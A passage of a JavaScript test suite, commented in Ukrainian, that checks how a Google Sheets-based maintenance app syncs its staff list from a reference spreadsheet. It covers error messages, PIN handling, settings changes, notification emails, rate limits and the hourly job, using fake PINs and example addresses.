    assert.equal(r.issues_total, 5);
    assert.match(r.note, /Зауважень: 5\.$/);
    for (const x of r.issues) assert.match(x.text, /[А-Яа-яІіЇїЄє]{4}/, 'текст зауваження — українською');
    const text = JSON.stringify(r);
    assert.ok(!text.includes('77x77') && !pinInText(text, '427') && !pinInText(text, '6060'), 'значення PIN у зауваження не потрапляє');
    assert.ok(!REF.sentinel.test(text));
    // люди із зауваженнями працюють без PIN / без типових ролей
    assert.equal(P.row('staff', 'E-101')['PIN (хеш)'], '');
    assert.equal(P.ok(login(P, 'E-101')).level, 'none');
    assert.equal(P.row('staff', 'E-104')['Ролі доступу'], '');
    assert.equal(login(P, 'E-104', '13572468').error, 'NO_ACCESS');
    assert.equal(P.row('staff', 'E-103')['ПІБ'], refPerson('E-103').name, 'діє перший рядок із таким emp_id');
    assert.equal(P.row('staff', 'E-300')['Email'], '');
    // pin_policy = required: без PIN не працює ніхто
    P.ok(P.admin('settings_save', { values: { pin_policy: 'required' } }));
    assert.equal(login(P, 'E-101').error, 'PIN_NOT_SET');
    assert.equal(login(P, 'E-103').error, 'PIN_NOT_SET');
    assert.equal(P.ok(login(P, 'E-105', '1122')).level, 'pin');
  });

  test('помилки довідника: без доступу, видалено, немає аркуша, немає стовпця, жодного активного → BAD_REQUEST українською, причина в staff_sync_note, «Персонал» не змінюється', () => {
    const P = refReady();
    const before = staffCells(P), syncedAt = setting(P, 'staff_synced_at');
    const full = refDemoSheets();
    P.advance(20 * MIN);
    const fail = (what, re, params) => {
      const logsAt = P.I.logs.length;
      const r = P.admin('staff_sync', params);
      assert.equal(r.ok, false, what);
      assert.equal(r.error, 'BAD_REQUEST', what);
      assert.match(r.message, re, what);
      assert.match(r.message, /[А-Яа-яІіЇїЄє]{5}/, what + ': українською');
      assert.doesNotMatch(r.message, /Document|permission|Exception|is missing|undefined/, what + ': без сирого тексту Google');
      assert.deepEqual(Object.keys(r).sort(), ['error', 'message', 'ok'], what + ': нічого зайвого у відповіді');
      assert.equal(staffCells(P), before, what + ': «Персонал» не змінено');
      assert.equal(setting(P, 'staff_synced_at'), syncedAt, what + ': час останнього вдалого оновлення той самий');
      const note = setting(P, 'staff_sync_note');
      assert.match(note, /^Не оновлено 25\.09\.2026 09:20: /, what);
      assert.ok(note.includes(r.message.slice(0, 80)), what + ': причина — в налаштуваннях');
      assert.equal(P.ok(P.admin('bootstrap')).settings.staff_sync_note, note, what + ': керівник бачить причину в застосунку');
      assert.equal(P.ok(login(P, 'E-101', '0427')).level, 'pin', what + ': люди працюють із попередніми даними');
      assert.equal(P.I.lock.held(), false, what);
      // у журналі виконання — лише текст помилки: жодних імен, PIN чи рядків довідника
      const logText = P.I.logs.slice(logsAt).map((l) => l.text).join('\n');
      assertNoSecrets(P, logText, what + ': журнал');
      assert.ok(!REF.people.some((x) => logText.includes(x.name) || logText.includes(x.short_name)), what + ': імена в журналі');
      return r;
    };
    // 1) немає доступу
    P.ref.setAccess(false);
    fail('немає доступу', /таблицю не знайдено або до неї немає доступу.*право перегляду обліковому запису, від імені якого працює скрипт/);
    P.ref.setAccess(true);
    // 2) немає аркуша посад / працівників (перейменували)
    P.ref.renameSheet('_REF_Positions', 'Посади');
    fail('немає аркуша посад', /немає аркуша «_REF_Positions»\. Перевірте назви аркушів у налаштуваннях/);
    P.ref.renameSheet('Посади', '_REF_Positions');
    P.ref.renameSheet('_REF_Employees', 'Люди');
    fail('немає аркуша працівників', /немає аркуша «_REF_Employees»/);
    P.ref.renameSheet('Люди', '_REF_Employees');
    // 3) немає обовʼязкового стовпця (статус), порожній аркуш, заголовки нижче пʼятого рядка
    P.ref.setSheet('_REF_Employees', full._REF_Employees.map((row, i) => (i === 0 ? row : row.filter((_, c) => c !== 4))));
    fail('немає стовпця «Статус»', /аркуш «_REF_Employees»: немає стовпця «статус»/);
    P.ref.setSheet('_REF_Employees', [['']]);
    fail('порожній аркуш', /аркуш «_REF_Employees»/);
    P.ref.setSheet('_REF_Employees', [['a'], ['b'], ['c'], ['d'], ['e'], ...full._REF_Employees.slice(1)]);
    fail('заголовки надто низько', /аркуш «_REF_Employees»/);
    P.ref.setSheet('_REF_Employees', full._REF_Employees);
    P.ref.setSheet('_REF_Positions', full._REF_Positions.map((row) => row.slice(1)));
    fail('аркуш посад без pos_id', /аркуш «_REF_Positions»/);
    P.ref.setSheet('_REF_Positions', full._REF_Positions);
    // 4) у довіднику не лишилося активних — схоже на помилку (зіпсований стовпець «Статус»): синхронізацію скасовано
    P.ref.setSheet('_REF_Employees', full._REF_Employees.map((row, i) => (i < 2 ? row : row.map((v, c) => (c === 4 ? 'Звільнений' : v)))));
    fail('жодного активного', /немає жодного активного працівника \(перевірте стовпець «статус»\) — синхронізацію скасовано/);
    P.ref.setSheet('_REF_Employees', full._REF_Employees);
    // 5) таблицю довідника видалено
    P.ref.remove();
    fail('таблицю видалено', /таблицю не знайдено або до неї немає доступу/);
    // довідник повернули → усе оновлюється, причина зникає
    P.ref = addRef(P);
    const ok = P.ok(P.admin('staff_sync'));
    assert.equal(ok.added + ok.updated + ok.deactivated, 0);
    assert.match(setting(P, 'staff_sync_note'), /^Оновлено 25\.09\.2026 09:20\./);
    assert.equal(setting(P, 'staff_synced_at'), P.iso());
    assert.equal(staffCells(P), before);
    // force: керівник підтвердив — справді всіх вимкнути
    P.ref.setSheet('_REF_Employees', full._REF_Employees.map((row, i) => (i < 2 ? row : row.map((v, c) => (c === 4 ? 'Звільнений' : v)))));
    const all = P.ok(P.admin('staff_sync', { force: true }));
    assert.deepEqual([all.active, all.deactivated], [0, 11]);
    assert.equal(login(P, 'E-101', '0427').error, 'NOT_FOUND');
    assert.equal(P.ok(P.admin('admin_check')).ok, true, 'аварійний PIN власника лишається');
  });

  test('ручний режим і сміття в налаштуваннях: staff_sync відхилено зрозумілим текстом; адресу сервер розпізнає сам', () => {
    const P = ready();
    configure(P);
    const before = staffCells(P);
    let r = P.admin('staff_sync');
    assert.equal(r.error, 'BAD_REQUEST');
    assert.equal(r.message, 'Довідник персоналу не підключено — вкажіть його адресу в налаштуваннях');
    assert.equal(P.I.calls.openById, undefined);
    // власник вписав у клітинку staff_source не адресу → режим лишається ручним
    const S = P.sheet('settings'), at = P.rows('settings').findIndex((x) => x['Параметр'] === 'staff_source') + 2;
    S.type(at, 2, 'десь на Диску');
    r = P.admin('staff_sync');
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /Довідник персоналу не підключено/);
    assert.equal(P.ok(P.call('bootstrap')).settings.staff_ref, false);
    assert.equal(P.I.calls.openById, undefined);
    assert.equal(staffCells(P), before);
    // readStaffRef_: адресу не розпізнано / порожня назва аркуша — зрозумілі помилки (не виняток Google)
    const bad = (S2) => { try { P.G.readStaffRef_(S2); } catch (e) { return String(e.message); } return ''; };
    assert.match(bad({ staff_source: 'десь на Диску', staff_ref_employees: 'A', staff_ref_positions: 'B' }), /Адресу довідника персоналу не розпізнано — вкажіть посилання на Google-таблицю довідника або її ID/);
    assert.match(bad({ staff_source: '', staff_ref_employees: 'A', staff_ref_positions: 'B' }), /Адресу довідника персоналу не розпізнано/);
    assert.equal(P.I.calls.openById, undefined, 'без адреси таблицю не відкриваємо');
    addRef(P);
    assert.match(bad({ staff_source: REF.id, staff_ref_employees: '', staff_ref_positions: '_REF_Positions' }), /немає аркуша «»/);
    assert.match(bad({ staff_source: REF.url, staff_ref_employees: '_REF_Employees', staff_ref_positions: 'Інший' }), /немає аркуша «Інший»/);
    // вдале читання: значення двох аркушів і звідки їх узято — більше нічого
    const ref = J(P.G.readStaffRef_({ staff_source: REF.url + '#gid=5', staff_ref_employees: '_REF_Employees', staff_ref_positions: '_REF_Positions' }));
    assert.deepEqual(Object.keys(ref).sort(), ['employees', 'id', 'positions', 'sheets']);
    assert.equal(ref.id, REF.id);
    assert.deepEqual(ref.sheets, ['_REF_Employees', '_REF_Positions']);
    assert.equal(ref.employees.length, 14);
    assert.equal(ref.positions.length, 7);
    // збій Google Таблиць (не «немає доступу») — окремий текст: спробувати ще раз
    const real = P.G.SpreadsheetApp;
    P.G.SpreadsheetApp = { openById() { throw new Error('Service Spreadsheets timed out while accessing document with id ' + REF.id + '.'); } };
    try {
      assert.match(bad({ staff_source: REF.id, staff_ref_employees: 'A', staff_ref_positions: 'B' }), /збій Google Таблиць\) — спробуйте ще раз за хвилину/);
    } finally { P.G.SpreadsheetApp = real; }
  });

  test('налаштування довідника змінилися, поки сервер його читав → запис скасовано («повторіть спробу»)', () => {
    const P = refReady();
    const before = staffCells(P), real = P.G.readStaffRef_;
    const S = P.sheet('settings'), at = P.rows('settings').findIndex((x) => x['Параметр'] === 'staff_ref_positions') + 2;
    editRef(P, { 'E-101': { pin: '8642' } });
    // інший керівник (або власник у таблиці) міняє назву аркуша саме під час читання довідника
    P.G.readStaffRef_ = function (S0) { const ref = real(S0); S.type(at, 2, 'Посади-2'); return ref; };
    let r;
    try { r = P.admin('staff_sync'); } finally { P.G.readStaffRef_ = real; }
    assert.equal(r.error, 'BAD_REQUEST');
    assert.equal(r.message, 'Налаштування довідника персоналу щойно змінилися — повторіть спробу');
    assert.equal(staffCells(P), before, 'прочитане за старими налаштуваннями не записано');
    assert.equal(P.I.lock.held(), false);
    S.type(at, 2, '_REF_Positions');
    P.ok(P.admin('staff_sync'));
    assert.equal(P.ok(login(P, 'E-101', '8642')).level, 'pin', 'повторна спроба — новий PIN із довідника діє');
  });
});

/* ================================================================== v1.2: settings_save і довідник */

describe('settings_save: підключення довідника персоналу', () => {
  test('нова адреса: сервер спершу читає довідник — не прочитав або довідник не годиться → BAD_REQUEST і нічого не збережено', () => {
    const P = ready();
    configure(P);
    P.save('staff', { id: 'S2', name: 'Ірина Майстер', role: 'manager', pin: '2580' });
    const before = staffCells(P), settingsBefore = JSON.stringify(P.sheet('settings').values());
    const same = (what) => {
      assert.equal(JSON.stringify(P.sheet('settings').values()), settingsBefore, what + ': аркуш «Налаштування» не змінено');
      assert.equal(staffCells(P), before, what + ': «Персонал» не змінено');
      assert.equal(P.ok(P.call('bootstrap')).settings.staff_ref, false, what);
      assert.equal(P.I.lock.held(), false, what);
    };
    const save = (values) => P.admin('settings_save', { values });
    // не адреса — перевірка самого значення (до читання)
    let r = save({ staff_source: 'десь на Диску', company: 'ТОВ «Нове»' });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /Вкажіть посилання на Google-таблицю довідника або її ID/);
    assert.equal(P.I.calls.openById, undefined);
    same('не адреса');
    // інше некоректне значення в тому самому запиті — теж до читання
    r = save({ staff_source: REF.url, digest_hour: 77 });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.equal(P.I.calls.openById, undefined, 'довідник не читаємо, доки значення не пройшли перевірку');
    same('некоректна година');
    // таблиці немає / немає доступу
    r = save({ staff_source: REF.url, company: 'ТОВ «Нове»' });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /Не вдалося відкрити довідник персоналу: таблицю не знайдено або до неї немає доступу/);
    assert.equal(P.I.calls.openById, 1);
    same('таблиці немає');
    P.ref = addRef(P);
    P.ref.setAccess(false);
    r = save({ staff_source: REF.id });
    assert.match(r.message, /немає доступу/);
    same('немає доступу');
    P.ref.setAccess(true);
    // немає аркуша (назву вказано в тому самому запиті — повідомлення називає саме її)
    r = save({ staff_source: REF.url, staff_ref_employees: 'Працівники' });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /немає аркуша «Працівники»/);
    same('немає аркуша');
    // немає стовпця
    const full = refDemoSheets();
    P.ref.setSheet('_REF_Employees', full._REF_Employees.map((row, i) => (i === 0 ? row : row.filter((_, c) => c !== 0))));
    r = save({ staff_source: REF.url, company: 'ТОВ «Нове»' });
    assert.equal(r.error, 'BAD_REQUEST');
    assert.match(r.message, /аркуш «_REF_Employees»: у перших пʼяти рядках немає заголовка «emp_id»/);
    same('немає стовпця emp_id');
    P.ref.setSheet('_REF_Employees', full._REF_Employees.map((row, i) => (i === 0 ? row : row.filter((_, c) => c !== 1))));
    r = save({ staff_source: REF.url });
    assert.match(r.message, /аркуш «_REF_Employees»: немає стовпця «піб повне»/);
    same('немає стовпця ПІБ');
    P.ref.setSheet('_REF_Employees', full._REF_Employees);
    // без прав керівника довідник навіть не читається
    const opens = P.I.calls.openById;
    assert.equal(P.call('settings_save', { values: { staff_source: REF.url } }).error, 'ADMIN_REQUIRED');
    assert.equal(as(P, P.ok(login(P, 'S1')).token, 'settings_save', { values: { staff_source: REF.url } }).error, 'ADMIN_REQUIRED');
    assert.equal(P.I.calls.openById, opens);
    // зайняте блокування → LOCKED, нічого не збережено
    P.I.lock.hold();
    assert.equal(save({ staff_source: REF.url }).error, 'LOCKED');
    P.I.lock.release();
    same('LOCKED');
    // ручні люди працюють, як працювали
    assert.equal(P.ok(adminLogin(P, 'S2', '2580')).admin, true);
  });

  test('вдале підключення: адреса, списки ролей і назви аркушів з того самого запиту діють одразу; відповідь містить staff_sync', () => {
    const P = ready();
    configure(P);
    P.save('staff', { id: 'S2', name: 'Ірина Майстер', role: 'manager', pin: '2580', email: 'manual.boss@example.com' });
    const book = addRef(P);
    book.renameSheet('_REF_Employees', 'Працівники');
    const mgr = P.ok(adminLogin(P, 'S2', '2580')).token;           // керівник із ручного списку підключає довідник особисто
    const r = P.ok(as(P, mgr, 'settings_save', { values: { staff_source: ' ' + REF.url + ' ', staff_ref_employees: 'Працівники', roles_admin: 'mech.admin', company: 'ТОВ «Довідник»' } }));
    assert.deepEqual(Object.keys(r).sort(), ['ok', 'settings', 'staff_sync']);
    assert.deepEqual([r.staff_sync.ok, r.staff_sync.total, r.staff_sync.active, r.staff_sync.added, r.staff_sync.with_pin, r.staff_sync.can_use, r.staff_sync.can_admin, r.staff_sync.issues_total],
      [true, 12, 11, 11, 9, 10, 1, 0], 'ролі керівника — уже за новим списком roles_admin');
    assert.equal(r.staff_sync.synced_at, P.iso());
    assert.equal(r.settings.staff_source, REF.url);
    assert.equal(r.settings.staff_ref, true);
    assert.equal(r.settings.staff_ref_employees, 'Працівники');
    assert.equal(r.settings.roles_admin, 'mech.admin');
    assert.equal(r.settings.company, 'ТОВ «Довідник»');
    assert.equal(r.settings.staff_sync_note, r.staff_sync.note);
    assert.equal(setting(P, 'staff_source'), REF.url);
    assert.equal(setting(P, 'company'), 'ТОВ «Довідник»');
    assert.equal(P.I.calls.openById, 1);
    assertClean(P, r, 'settings_save + довідник');
    // режим довідника: ручні люди більше не діють (і токен ручного керівника — теж), люди з довідника — діють
    assert.equal(P.rows('staff').length, 2 + 11);
    assert.equal(P.row('staff', 'S2')['Джерело'], 'Вручну');
    assert.equal(as(P, mgr, 'admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(login(P, 'S2', '2580').error, 'NOT_FOUND');
    assert.equal(P.ok(adminLogin(P, 'E-109', '7788')).admin, true);
    assert.equal(adminLogin(P, 'E-105', '1122').error, 'NO_ACCESS', 'line.admin уже не в roles_admin');
    assert.equal(P.ok(login(P, 'E-105', '1122')).caps.admin, false);
    const ST = P.sheet('staff');
    assert.match(ST.noteAt(1, ST.col('ID')), /Персонал підключено до довідника/);
    // те саме значення адреси ще раз (і інші параметри) — звичайне збереження: довідник не читається
    let r2 = P.ok(P.admin('settings_save', { values: { staff_source: REF.url, warn_days: 5 } }));
    assert.equal('staff_sync' in r2, false);
    assert.equal(P.I.calls.openById, 1);
    r2 = P.ok(P.admin('settings_save', { values: { staff_source: REF.id } }));     // той самий довідник, записаний як ID
    assert.equal(P.I.calls.openById, 1);
    assert.equal(setting(P, 'staff_source'), REF.id);
    // зміна списку ролей без адреси — звичайне збереження; права людей міняються одразу (ролі зберігаються в «Персонал»)
    r2 = P.ok(P.admin('settings_save', { values: { roles_admin: 'line.admin mech.admin admin' } }));
    assert.equal('staff_sync' in r2, false);
    assert.equal(P.I.calls.openById, 1);
    assert.equal(P.ok(adminLogin(P, 'E-105', '1122')).admin, true);
    // зміна назви аркуша при підключеному довіднику: спершу читання за новою назвою
    let r3 = P.admin('settings_save', { values: { staff_ref_positions: 'Посади', company: 'ТОВ «Інше»' } });
    assert.equal(r3.error, 'BAD_REQUEST');
    assert.match(r3.message, /немає аркуша «Посади»/);
    assert.equal(setting(P, 'staff_ref_positions'), '_REF_Positions');
    assert.equal(setting(P, 'company'), 'ТОВ «Довідник»');
    assert.doesNotMatch(setting(P, 'staff_sync_note'), /Не оновлено/, 'невдала спроба змінити налаштування — не збій синхронізації');
    book.renameSheet('_REF_Positions', 'Посади');
    r3 = P.ok(P.admin('settings_save', { values: { staff_ref_positions: 'Посади' } }));
    assert.equal(r3.staff_sync.total, 12);
    assert.equal(r3.staff_sync.added + r3.staff_sync.updated + r3.staff_sync.deactivated, 0);
    assert.equal(setting(P, 'staff_ref_positions'), 'Посади');
    // порожня назва аркуша = типова назва (якої в цьому довіднику вже немає) → відмова
    r3 = P.admin('settings_save', { values: { staff_ref_positions: '' } });
    assert.match(r3.message, /немає аркуша «_REF_Positions»/);
    assert.equal(setting(P, 'staff_ref_positions'), 'Посади');
    // інший довідник (інша таблиця) — підключається так само, людей старого вимкнено
    const other = P.I.addSpreadsheet({ id: '1OTHERrefFAKE000000000000000000000000000000ab', sheets: {
      'Працівники': [['emp_id', 'ПІБ повне', 'Статус', 'pos_id', 'PIN'], ['N-1', 'Інший Довідник Тестович', 'активний', 'P1', '4321']],
      'Посади': [['pos_id', 'Назва посади', 'Ролі типові'], ['P1', 'Начальник зміни', 'line.use line.admin']] } });
    const r4 = P.ok(P.admin('settings_save', { values: { staff_source: other.url } }));
    assert.deepEqual([r4.staff_sync.total, r4.staff_sync.active, r4.staff_sync.added, r4.staff_sync.deactivated, r4.staff_sync.can_admin], [1, 1, 1, 11, 1]);
    assert.equal(login(P, 'E-109', '7788').error, 'NOT_FOUND');
    assert.equal(P.ok(adminLogin(P, 'N-1', '4321')).admin, true);
  });

  test('підключення, заміна й відключення довідника: лист керівникам (і тим, хто отримував листи до зміни); зміна доводиться до кінця; не більше 6 перемикань за 6 годин', () => {
    const P = ready({ ui: true });
    configure(P);
    P.save('staff', { id: 'S2', name: 'Ірина Майстер', role: 'manager', pin: '2580', email: 'manual.boss@example.com' });
    addRef(P);
    const mgr = P.ok(adminLogin(P, 'S2', '2580')).token;
    const sec = () => P.rows('notices').filter((x) => /^staffref:/.test(x['Ключ']));
    // невдалі спроби (немає доступу до таблиці): без листів і не в рахунок
    for (let i = 0; i < 8; i++) {
      assert.equal(as(P, mgr, 'settings_save', { values: { staff_source: 'https://docs.google.com/spreadsheets/d/1NOPEnoSuchTable' + String(i).padStart(28, '0') + '/edit' } }).error, 'BAD_REQUEST');
    }
    assert.equal(P.I.mails.length, 0);
    assert.equal(P.I.cache.get('fl_ref_n'), null);
    // 1) підключення особистим входом керівника з ручного списку
    P.ok(as(P, mgr, 'settings_save', { values: { staff_source: REF.url } }, 'Планшет майстра'));
    assert.equal(P.I.mails.length, 1);
    let m = P.I.mails[0];
    assert.equal(m.subject, 'Довідник персоналу підключено');
    assert.deepEqual(m.to.split(',').sort(), ['manual.boss@example.com', 'master.demo@example.com', 'mechanic.demo@example.com'],
      'нові отримувачі (з довідника) і той, хто отримував листи до зміни');
    for (const body of [m.htmlBody, m.body]) {
      assert.ok(body.includes('Ірина Майстер (особистий вхід)'));
      assert.ok(body.includes('Планшет майстра'));
      assert.ok(body.includes(REF.url));
      assert.match(body, /активних: 11, з PIN: 9, доступ до ліній: 10, до «Керівництва»: 2/);
      assert.match(body, /Якщо ви цього не робили/);
      for (const pin of [...REF_PINS, '2580']) assert.ok(!pinInText(body.split(REF.url).join(''), pin), 'PIN у листі');
      assert.ok(!REF.sentinel.test(body));
    }
    assert.deepEqual(sec().map((x) => [x['Тип'], x['Статус']]), [['Безпека входу', 'Надіслано']]);
    assert.equal(JSON.parse(P.I.cache.get('fl_ref_n')).n, 1);
    // 2) керівник із довідника перемикає на іншу таблицю, де його самого немає: зміна доводиться до кінця —
    //    адреса збережена разом із новими людьми (не «нові люди зі старою адресою»)
    P.advance(MIN);
    const boss = adminTokenOf(P, 'E-105');
    const other = P.I.addSpreadsheet({ id: '1OTHERrefFAKE000000000000000000000000000000ab', sheets: {
      '_REF_Employees': [['emp_id', 'ПІБ повне', 'Статус', 'pos_id', 'PIN', 'email'], ['N-1', 'Інший Довідник Тестович', 'активний', 'P1', '4321', 'n1@example.com']],
      '_REF_Positions': [['pos_id', 'Назва посади', 'Ролі типові'], ['P1', 'Начальник зміни', 'line.use line.admin']] } });
    const r2 = P.ok(as(P, boss, 'settings_save', { values: { staff_source: other.url } }, 'Чужий ноутбук'));
    assert.deepEqual([r2.staff_sync.active, r2.staff_sync.added, r2.staff_sync.deactivated], [1, 1, 11]);
    assert.equal(setting(P, 'staff_source'), other.url);
    assert.equal(P.ok(P.call('bootstrap')).staff.map((x) => x.id).join(), 'N-1');
    assert.equal(as(P, boss, 'admin_check').error, 'ADMIN_REQUIRED', 'сам він у новому довіднику не керівник');
    assert.equal(P.I.mails.length, 2);
    m = P.I.mails[1];
    assert.equal(m.subject, 'Довідник персоналу підключено');
    assert.deepEqual(m.to.split(',').sort(), ['master.demo@example.com', 'mechanic.demo@example.com', 'n1@example.com'],
      'керівники зі старого довідника дізнаються про заміну, хоч у новому їх уже немає');
    assert.ok(m.body.includes(refPerson('E-105').name + ' (особистий вхід)') && m.body.includes('Чужий ноутбук') && m.body.includes(other.url));
    // 3) відключення аварійним PIN власника
    P.advance(MIN);
    const r3 = P.ok(P.admin('settings_save', { values: { staff_source: '' } }));
    assert.equal('staff_sync' in r3, false);
    assert.equal(P.I.mails.length, 3);
    m = P.I.mails[2];
    assert.equal(m.subject, 'Довідник персоналу відключено — персонал знову ведеться вручну');
    assert.ok(m.to.split(',').includes('n1@example.com') && m.to.split(',').includes('manual.boss@example.com'));
    assert.ok(m.body.includes('аварійний PIN власника') && m.body.includes('Кабінет керівника'));
    assert.equal(sec().length, 3);
    // збереження без зміни режиму (та сама адреса, інші параметри) — не перемикання: без листа й не в рахунок
    P.ok(P.admin('settings_save', { values: { staff_source: '', warn_days: 4 } }));
    assert.equal(P.I.mails.length, 3);
    assert.equal(JSON.parse(P.I.cache.get('fl_ref_n')).n, 3);
    // 4) ліміт: шосте перемикання за 6 годин — ще можна, сьоме — ні (нічого не змінюється, листа немає)
    for (const src of [REF.url, '', REF.url]) { P.advance(MIN); P.ok(P.admin('settings_save', { values: { staff_source: src } })); }
    assert.equal(P.I.mails.length, 6);
    P.advance(MIN);
    const lim = P.admin('settings_save', { values: { staff_source: '', company: 'ТОВ «Сьома спроба»' } });
    assert.equal(lim.error, 'RATE_LIMIT');
    assert.match(lim.message, /Довідник персоналу вже кілька разів перемикали за останні години/);
    assert.equal(P.admin('settings_save', { values: { staff_source: other.url } }).error, 'RATE_LIMIT');
    assert.equal(setting(P, 'staff_source'), REF.url);
    assert.notEqual(setting(P, 'company'), 'ТОВ «Сьома спроба»');
    assert.equal(P.I.mails.length, 6);
    assert.equal(P.ok(P.admin('settings_save', { values: { warn_days: 6 } })).ok, true, 'інші налаштування зберігаються, як завжди');
    // меню таблиці (власник) лімітом не обмежене й знімає його разом із паузами входу; саме минає за 6 годин
    assert.equal(J(P.G.unlockLogins()).ok, true);
    assert.equal(P.ok(P.admin('settings_save', { values: { staff_source: '' } })).ok, true);
    assert.equal(P.I.mails.length, 7);
    assert.equal(P.I.lock.held(), false);
  });

  test('очищення адреси → назад до ручного ведення: просто зберігається, довідник не читається; примітка з аркуша зникає', () => {
    const P = refReady();
    P.save('lines', { id: 'L1', name: 'Лінія 1' });
    const tok = adminTokenOf(P, 'E-109');
    const opens = P.I.calls.openById;
    P.ref.setAccess(false);                                      // довідник зник — саме тому повертаються до ручного ведення
    const r = P.ok(as(P, tok, 'settings_save', { values: { staff_source: '' } }));
    assert.equal('staff_sync' in r, false);
    assert.equal(r.settings.staff_ref, false);
    assert.equal(r.settings.staff_source, '');
    assert.equal(P.I.calls.openById, opens);
    assert.equal(setting(P, 'staff_source'), '');
    const ST = P.sheet('staff');
    assert.equal(ST.noteAt(1, ST.col('ID')) || '', '');
    // люди з довідника в ручному режимі не діють (рядки лишаються); далі — аварійний PIN власника і ручний список
    assert.equal(P.rows('staff').length, 11);
    assert.equal(as(P, tok, 'admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(login(P, 'E-109', '7788').error, 'NOT_FOUND');
    assert.equal(P.ok(P.call('bootstrap')).staff.length, 0);
    assert.equal(P.admin('staff_sync').error, 'BAD_REQUEST');
    P.save('staff', { id: 'S1', name: 'Олена Коваленко', role: 'operator', line_ids: 'L1', pin: '1111' });
    assert.equal(P.ok(login(P, 'S1', '1111')).level, 'pin');
    assert.equal(P.admin('save', { table: 'staff', row: { id: 'E-101', name: 'Правка рядка довідника' } }).error, 'BAD_REQUEST');
    // … і знову підключили: ті самі рядки оживають, ручні — ні
    P.ref.setAccess(true);
    const again = P.ok(P.admin('settings_save', { values: { staff_source: REF.url } })).staff_sync;
    assert.deepEqual([again.active, again.added, again.updated, again.deactivated], [11, 0, 0, 0]);
    assert.equal(P.ok(adminLogin(P, 'E-109', '7788')).admin, true);
    assert.equal(login(P, 'S1', '1111').error, 'NOT_FOUND');
    assert.match(ST.noteAt(1, ST.col('ID')), /Персонал підключено до довідника/);
  });
});

/* ================================================================== v1.2: задачі, setup і меню з довідником */

describe('довідник персоналу: щогодинна задача, setup, меню, отримувачі листів', () => {
  test('hourlyJob: спершу персонал із довідника (у результаті й журналі — лише числа); зламаний довідник не зупиняє перевірку строків ТО', () => {
    const P = refReady();
    P.save('lines', { id: 'L1', name: 'Лінія фасування №1' });
    P.save('rules', { id: 'R1', line_id: 'L1', title: 'ТО-1 фасувального автомата', work_type: 'to', interval_days: 30 });
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    // ручний режим: задача довідник не чіпає
    const M = ready();
    assert.equal('staff_sync' in J(M.G.hourlyJob()), false);
    assert.equal(M.I.calls.openById, undefined);
    // зміна в довіднику доходить сама — без дій керівника
    editRef(P, { 'E-101': { pin: '8642' }, 'E-103': { status: 'Звільнений' } });
    P.advance(HOUR);
    let logsAt = P.I.logs.length;
    let r = J(P.G.hourlyJob());
    assert.deepEqual(r.staff_sync, { ok: true, total: 12, active: 10, added: 0, updated: 0, deactivated: 1, with_pin: 9, can_use: 9, can_admin: 2, issues: 0 });
    assert.equal(P.ok(login(P, 'E-101', '8642')).level, 'pin');
    assert.equal(login(P, 'E-103').error, 'NOT_FOUND');
    assert.match(setting(P, 'staff_sync_note'), /^Оновлено 25\.09\.2026 10:00\./);
    let logText = P.I.logs.slice(logsAt).map((l) => l.text).join('\n');
    assert.match(logText, /hourlyJob: \{.*"staff_sync":\{"ok":true,"total":12/);
    assert.ok(!REF.people.some((x) => logText.includes(x.name) || logText.includes(x.short_name)), 'у журналі задачі — без імен');
    assertNoSecrets(P, logText, 'журнал задачі', [...REF_PINS, '8642']);
    // довідник недоступний саме тоді, коли настав строк ТО
    P.ref.setAccess(false);
    P.advance(31 * DAY);
    logsAt = P.I.logs.length;
    r = J(P.G.hourlyJob());
    assert.equal(r.ok, true);
    assert.deepEqual(Object.keys(r.staff_sync).sort(), ['error', 'message', 'ok']);
    assert.equal(r.staff_sync.ok, false);
    assert.equal(r.staff_sync.error, 'BAD_REQUEST');
    assert.match(r.staff_sync.message, /немає доступу/);
    assert.deepEqual([r.due, r.alerts, r.sent, r.failed], [1, 1, 1, 0], 'перевірку строків виконано, лист надіслано');
    const mail = P.I.mails.find((m) => /ТО-1 фасувального автомата/.test(m.subject + m.body + (m.htmlBody || '')));
    assert.ok(mail, 'лист про строк ТО');
    assert.equal(mail.to, 'boss@example.com,master.demo@example.com,mechanic.demo@example.com', 'manager_emails і люди з ролями roles_notify (email — з довідника)');
    assert.match(setting(P, 'staff_sync_note'), /^Не оновлено 26\.10\.2026 \d\d:00: Не вдалося відкрити довідник персоналу/);
    logText = P.I.logs.slice(logsAt).map((l) => l.text).join('\n');
    assert.match(logText, /Персонал із довідника не оновлено: Не вдалося відкрити довідник персоналу/);
    assertNoSecrets(P, logText, 'журнал задачі (збій)', [...REF_PINS, '8642']);
    assert.equal(P.ok(login(P, 'E-101', '8642')).level, 'pin', 'люди працюють із попередніми даними');
    // зіпсований довідник (немає стовпця) — теж не зупиняє; щойно полагодили — наступна година оновлює
    P.ref.setAccess(true);
    P.ref.setSheet('_REF_Employees', [['emp_id', 'ПІБ повне'], ['E-101', 'Хтось']]);
    P.advance(HOUR);
    r = J(P.G.hourlyJob());
    assert.equal(r.ok, true);
    assert.match(r.staff_sync.message, /немає стовпця/);
    assert.equal(r.alerts, 0, 'сповіщення про той самий строк — один раз');
    editRef(P);
    P.advance(HOUR);
    r = J(P.G.hourlyJob());
    assert.equal(r.staff_sync.ok, true);
    assert.equal(r.staff_sync.active, 10);
    assert.equal(P.I.lock.held(), false);
    // блокування зайняте: синхронізація не вдалася (LOCKED), сама задача — теж LOCKED (спробує наступної години)
    P.I.lock.hold();
    assert.equal(J(P.G.hourlyJob()).error, 'LOCKED');
    P.I.lock.release();
  });

  test('setup() з підключеним довідником: оновлює персонал; довідник недоступний — setup завершується, причина — у підсумку', () => {
    const P = refReady({ ui: true });
    P.I.ui.alerts.length = 0;
    editRef(P, { 'E-101': { pin: '8642' } });
    let r = J(P.G.setup());
    assert.equal(r.ok, true);
    assert.deepEqual(r.staff_sync, { ok: true, total: 12, active: 11, added: 0, updated: 0, deactivated: 0, with_pin: 9, can_use: 10, can_admin: 2, issues: 0 });
    assert.equal(P.ok(login(P, 'E-101', '8642')).level, 'pin', 'новий PIN із довідника діє (зміна самого PIN у «змінено» не рахується)');
